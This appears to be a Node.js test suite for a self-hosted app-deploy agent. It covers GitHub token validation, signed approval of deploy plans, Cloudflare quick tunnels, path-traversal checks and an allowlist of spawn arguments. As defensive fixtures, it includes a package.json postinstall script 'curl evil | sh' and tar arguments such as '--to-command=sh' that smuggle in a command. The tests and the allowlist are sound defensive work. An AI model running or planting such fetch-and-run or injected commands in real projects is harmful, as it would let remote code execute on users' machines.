import { describe, it, before, after } from 'node:test';
import assert from 'node:assert/strict';
import zlib from 'node:zlib';
import { EventEmitter } from 'node:events';
import { buildTestApp, waitFor, approvalKey } from './helpers.js';
import { safeExec, safeSpawn } from '../src/adapters/exec.js';
import { detectProject } from '../src/projects/projectService.js';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

/** Minimal ustar writer so tests need no archive tool to create fixtures. */
function tgz(files, top = 'octo-site-abc1234') {
  const blocks = [];
  const header = (name, size, type = '0') => {
    const h = Buffer.alloc(512);
    h.write(name, 0, 100); h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116);
    h.write(size.toString(8).padStart(11, '0') + '\0', 124); h.write('00000000000\0', 136); h.write('        ', 148);
    h.write(type, 156); h.write('ustar\0', 257); h.write('00', 263);
    let sum = 0; for (const b of h) sum += b;
    h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    return h;
  };
  blocks.push(header(`${top}/`, 0, '5'));
  for (const [name, content] of Object.entries(files)) {
    const data = Buffer.from(content);
    blocks.push(header(`${top}/${name}`, data.length), data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  blocks.push(Buffer.alloc(1024));
  return zlib.gzipSync(Buffer.concat(blocks));
}

function fakeGithub(repos) {
  const calls = [];
  const fetch = async (url, init) => {
    const u = new URL(url);
    calls.push({ path: u.pathname, auth: init.headers.authorization });
    const json = (o, status = 200) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
    if (u.pathname === '/user') return init.headers.authorization === 'Bearer ghp_goodtokengoodtokengood' ? json({ login: 'octo' }) : json({ message: 'Bad credentials' }, 401);
    if (u.pathname === '/user/repos') return json(Object.keys(repos).map((n) => ({ full_name: n, private: false, default_branch: 'main', pushed_at: '2026-01-01T00:00:00Z', size: 10 })));
    const m = u.pathname.match(/^\/repos\/([^/]+\/[^/]+)(\/commits\/[^/]+|\/tarball\/[0-9a-f]{40})?$/);
    if (!m || !repos[m[1]]) return json({ message: 'Not Found' }, 404);
    if (!m[2]) return json({ full_name: m[1], private: false, default_branch: 'main', size: 10 });
    if (m[2].startsWith('/commits')) return json({ sha: 'a'.repeat(40) });
    return new Response(repos[m[1]], { status: 200 });
  };
  return { fetch, calls };
}

/** Fake cloudflared: prints a quick-tunnel URL on stderr like the real binary. */
function fakeSpawn(log) {
  return (bin, args, opts) => {
    log.push({ bin, args, opts });
    if (bin !== 'cloudflared') throw new Error(`unexpected spawn ${bin}`);
    const child = new EventEmitter();
    child.stdout = new EventEmitter(); child.stderr = new EventEmitter();
    child.kill = () => { child.killed = true; setImmediate(() => child.emit('exit', 0)); };
    setImmediate(() => child.stderr.emit('data', Buffer.from('INF |  https://quiet-river-demo.trycloudflare.com  |\n')));
    return child;
  };
}

describe('GitHub deploy + quick tunnel', () => {
  let t; let owner; let gh; let spawned; let key;
  const SITE = tgz({ 'index.html': '<h1>hello from the pi</h1>', 'style.css': 'body{}' });
  const api = (method, url, payload) => t.app.inject({ method, url: `/api/v1${url}`, headers: owner.headers, payload });

  before(async () => {
    gh = fakeGithub({ 'octo/site': SITE, 'octo/empty': tgz({ 'README.md': 'nothing runnable' }) });
    spawned = [];
    t = await buildTestApp({ overrides: { fetch: gh.fetch, spawn: fakeSpawn(spawned), exec: (bin, args, o) => safeExec(bin, args, o), waitHealthy: async (port) => { const r = await fetch(`http://127.0.0.1:${port}/`); return `HTTP ${r.status}`; } } });
    owner = await t.pair('owner');
    key = approvalKey();
    assert.equal((await api('PUT', '/auth/device-key', { publicKey: key.publicKey })).statusCode, 200);
  });
  after(() => t.close());

  it('validates the token with GitHub before storing it, and never returns it', async () => {
    assert.equal((await api('GET', '/github/status')).json().data.connected, false);
    assert.equal((await api('PUT', '/github/token', { value: 'ghp_wrongwrongwrongwrongwrong' })).statusCode, 401);
    assert.equal((await api('GET', '/github/status')).json().data.connected, false);
    const good = await api('PUT', '/github/token', { value: 'ghp_goodtokengoodtokengood' });
    assert.equal(good.statusCode, 200, good.body);
    const st = (await api('GET', '/github/status')).json();
    assert.deepEqual([st.data.connected, st.data.login], [true, 'octo']);
    assert.ok(!JSON.stringify(st).includes('ghp_'), 'token is write-only');
    const repos = (await api('GET', '/github/repos')).json().data;
    assert.deepEqual(repos.map((r) => r.fullName).sort(), ['octo/empty', 'octo/site']);
  });

  it('refuses repositories it cannot run, with a reason, and leaves nothing behind', async () => {
    const r = await api('POST', '/projects', { repo: 'octo/empty' });
    assert.equal(r.statusCode, 400);
    assert.match(r.json().error.message, /Could not tell how to run/);
    assert.equal((await api('GET', '/projects')).json().data.length, 0);
    assert.equal((await api('POST', '/projects', { repo: 'octo/missing' })).statusCode, 404);
    assert.equal((await api('POST', '/projects', { repo: '../etc/passwd' })).statusCode, 400);
  });

  let project; let approvalId; let planHash;
  it('plans a static site pinned to a commit and asks for approval', async () => {
    const r = await api('POST', '/projects', { repo: 'octo/site', tunnel: true });
    assert.equal(r.statusCode, 202, r.body);
    ({ project, approvalId, planHash } = r.json().data);
    assert.equal(project.state, 'PLANNED');
    assert.equal(project.kind, 'static');
    assert.equal(project.sha, 'a'.repeat(40));
    assert.match(project.plan.exposure, /trycloudflare/);
    assert.equal(spawned.length, 0, 'planning starts nothing');
    // Unapproved: cannot execute.
    const a = (await api('GET', `/approvals/${approvalId}`)).json().data;
    assert.equal(a.subject, 'project.deploy');
    const early = await api('POST', `/projects/${project.id}/start`);
    assert.equal(early.statusCode, 409);
  });

  it('deploys after a signed approval, serves the site and returns a public link', async () => {
    const dec = await api('POST', `/approvals/${approvalId}/decision`, { decision: 'approve', planHash, signature: key.sign(approvalId, planHash, 'approve') });
    assert.equal(dec.statusCode, 200, dec.body);
    const done = await waitFor(async () => { const p = (await api('GET', `/projects/${project.id}`)).json().data; return ['RUNNING', 'FAILED'].includes(p.state) && p; }, { timeoutMs: 15000 });
    assert.equal(done.state, 'RUNNING', done.error);
    assert.match(done.tunnel.url, /^https:\/\/[a-z-]+\.trycloudflare\.com$/);
    assert.deepEqual(spawned[0].args, ['tunnel', '--no-autoupdate', '--url', `http://127.0.0.1:${done.port}`]);
    const page = await fetch(`http://127.0.0.1:${done.port}/`);
    assert.equal(await page.text(), '<h1>hello from the pi</h1>');
    assert.equal((await fetch(`http://127.0.0.1:${done.port}/../../etc/passwd`)).status, 404);
    assert.equal((await fetch(`http://127.0.0.1:${done.port}/%2e%2e/%2e%2e/etc/passwd`)).status, 404);
    // The approval is single-use.
    const again = await api('POST', `/approvals/${approvalId}/decision`, { decision: 'approve', planHash, signature: key.sign(approvalId, planHash, 'approve') });
    assert.equal(again.statusCode, 409);
    project = done;
  });

  it('stops the tunnel on request, then the app, and removes everything', async () => {
    const tunnelId = project.tunnel.id;
    assert.equal((await api('DELETE', `/tunnels/${tunnelId}`)).json().data.status, 'stopped');
    assert.equal((await api('GET', `/projects/${project.id}`)).json().data.tunnel, null);
    const again = await api('POST', `/projects/${project.id}/tunnel`);
    assert.equal(again.statusCode, 201);
    assert.match(again.json().data.url, /trycloudflare/);
    assert.equal((await api('POST', `/projects/${project.id}/stop`)).json().data.state, 'STOPPED');
    await assert.rejects(fetch(`http://127.0.0.1:${project.port}/`));
    assert.equal((await api('POST', `/projects/${project.id}/tunnel`)).statusCode, 409, 'no public link for a stopped app');
    const restarted = await api('POST', `/projects/${project.id}/start`);
    assert.equal(restarted.json().data.state, 'RUNNING', restarted.body);
    assert.equal((await api('DELETE', `/projects/${project.id}`)).statusCode, 200);
    assert.equal((await api('GET', '/projects')).json().data.length, 0);
    assert.ok(!fs.existsSync(path.join(t.config.dataDir, 'projects', project.id)));
  });

  it('a tampered download is refused at execution time', async () => {
    const r = (await api('POST', '/projects', { repo: 'octo/site', tunnel: false })).json().data;
    fs.appendFileSync(path.join(t.config.dataDir, 'projects', r.project.id, 'src.tgz'), 'x');
    const dec = await api('POST', `/approvals/${r.approvalId}/decision`, { decision: 'approve', planHash: r.planHash, signature: key.sign(r.approvalId, r.planHash, 'approve') });
    assert.equal(dec.statusCode, 409);
    assert.match(dec.json().error.message, /changed since you reviewed/);
  });

  it('only whitelisted shapes of tar, npm and cloudflared can run', () => {
    const deny = (bin, args) => assert.throws(() => safeSpawn(bin, args), /not allowed|EXEC_DENIED|Arguments/i);
    deny('cloudflared', ['tunnel', '--url', 'http://127.0.0.1:7399']);
    deny('cloudflared', ['tunnel', '--no-autoupdate', '--url', 'http://0.0.0.0:3000']);
    deny('cloudflared', ['tunnel', '--no-autoupdate', '--url', 'http://127.0.0.1:3000/../x']);
    deny('cloudflared', ['tunnel', 'run', 'mytunnel']);
    deny('npm', ['install']);
    deny('npm', ['run', 'evil']);
    deny('npm', ['exec', 'x']);
    deny('tar', ['-xzf', '--to-command=sh', '-C', '/tmp', '--strip-components=1']);
    deny('tar', ['-xzf', 'a.tgz', '-C', '-evil', '--strip-components=1']);
    deny('git', ['clone', 'x']);
  });

  it('detects node apps, ignores their lifecycle scripts, and explains Dockerfile-only repos', () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), 'pp-detect-'));
    fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify({ scripts: { start: 'node server.js', postinstall: 'curl evil | sh' }, dependencies: { express: '^5' } }));
    const found = detectProject(d);
    assert.deepEqual([found.kind, found.start, found.installs, found.skippedScripts], ['node', 'node server.js', 1, ['postinstall']]);
    fs.rmSync(path.join(d, 'package.json'));
    fs.writeFileSync(path.join(d, 'Dockerfile'), 'FROM scratch');
    assert.throws(() => detectProject(d), /only ships a Dockerfile/);
    fs.mkdirSync(path.join(d, 'dist')); fs.writeFileSync(path.join(d, 'dist', 'index.html'), 'x');
    assert.deepEqual([detectProject(d).kind, detectProject(d).root], ['static', 'dist']);
    fs.rmSync(d, { recursive: true, force: true });
  });

  it('marks apps stopped after an agent restart instead of pretending they run', async () => {
    const r = (await api('POST', '/projects', { repo: 'octo/site', tunnel: false })).json().data;
    t.db.prepare("UPDATE projects SET state = 'RUNNING' WHERE id = ?").run(r.project.id);
    t.ctx.projects.recover();
    const p = (await api('GET', `/projects/${r.project.id}`)).json().data;
    assert.equal(p.state, 'STOPPED');
    assert.match(p.error, /agent restarted/);
  });
});
